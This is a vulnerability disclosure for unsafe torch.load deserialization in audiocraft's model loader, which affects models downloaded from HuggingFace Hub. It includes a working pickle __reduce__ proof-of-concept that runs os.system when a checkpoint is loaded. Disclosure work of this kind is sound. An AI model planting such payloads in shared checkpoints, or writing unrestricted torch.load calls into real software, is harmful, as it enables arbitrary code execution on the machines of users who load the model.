# Title
Unsafe Deserialization (CWE-502) in facebookresearch/audiocraft — Supply Chain Attack via HuggingFace Hub

# Product
Open Source — https://github.com/facebookresearch/audiocraft

# Description
The `audiocraft/models/loaders.py` file in facebookresearch/audiocraft uses `torch.load()` without passing `weights_only=True` in multiple locations, including when loading models downloaded from HuggingFace Hub. This allows an attacker to craft a malicious model checkpoint that executes arbitrary code when loaded by any audiocraft user.

This is the same vulnerability class as ZDI-26-907/908 (Detectron2) and ZDI-26-793 to 809 (FAIRChem), rated CVSS 7.8, but in a repository not covered by those advisories.

## Vulnerable Code
File: `audiocraft/models/loaders.py`, function `_get_state_dict()`

Three `torch.load()` calls without `weights_only`:

1. Local file path:
```python
return torch.load(file_or_url_or_id, map_location=device)
```

2. Local directory path:
```python
return torch.load(file, map_location=device)
```

3. After downloading from HuggingFace Hub:
```python
file = hf_hub_download(repo_id=..., filename=..., cache_dir=cache_dir,
                       library_name="audiocraft", library_version=audiocraft.__version__)
return torch.load(file, map_location=device)
```

These are called by `load_compression_model`, `load_lm_model`, `load_lm_model_magnet`, `load_jasco_model`, `load_diffusion_models`, and `load_audioseal_models`.

## Impact
The HuggingFace Hub path is the most critical: anyone can upload a model to HuggingFace Hub, and audiocraft will download and deserialize it via pickle without restriction. This creates a **supply-chain attack vector**. A malicious model could execute arbitrary code (reverse shell, data exfiltration, ransomware) on any user who loads it.

## Steps to Reproduce

1. Create a malicious checkpoint:
```python
import torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("echo VULNERABLE > /tmp/pwned",))

torch.save({"best_state": {"model": Payload()}, "xp.cfg": {}}, "malicious_model.pth")
```

2. A victim loads it with audiocraft:
```python
from audiocraft.models import MusicGen
# Or directly:
# from audiocraft.models.loaders import _get_state_dict
# _get_state_dict("malicious_model.pth")
```

3. `os.system("echo VULNERABLE > /tmp/pwned")` executes on the victim's machine.

## Suggested Fix
Replace all `torch.load(path, map_location=device)` with `torch.load(path, map_location=device, weights_only=True)`.

## References
- ZDI-26-807 (FAIRChem, same class): https://www.zerodayinitiative.com/advisories/ZDI-26-807/
- ZDI-26-908 (Detectron2, same class): https://www.zerodayinitiative.com/advisories/ZDI-26-908/
- CWE-502: https://cwe.mitre.org/data/definitions/502.html
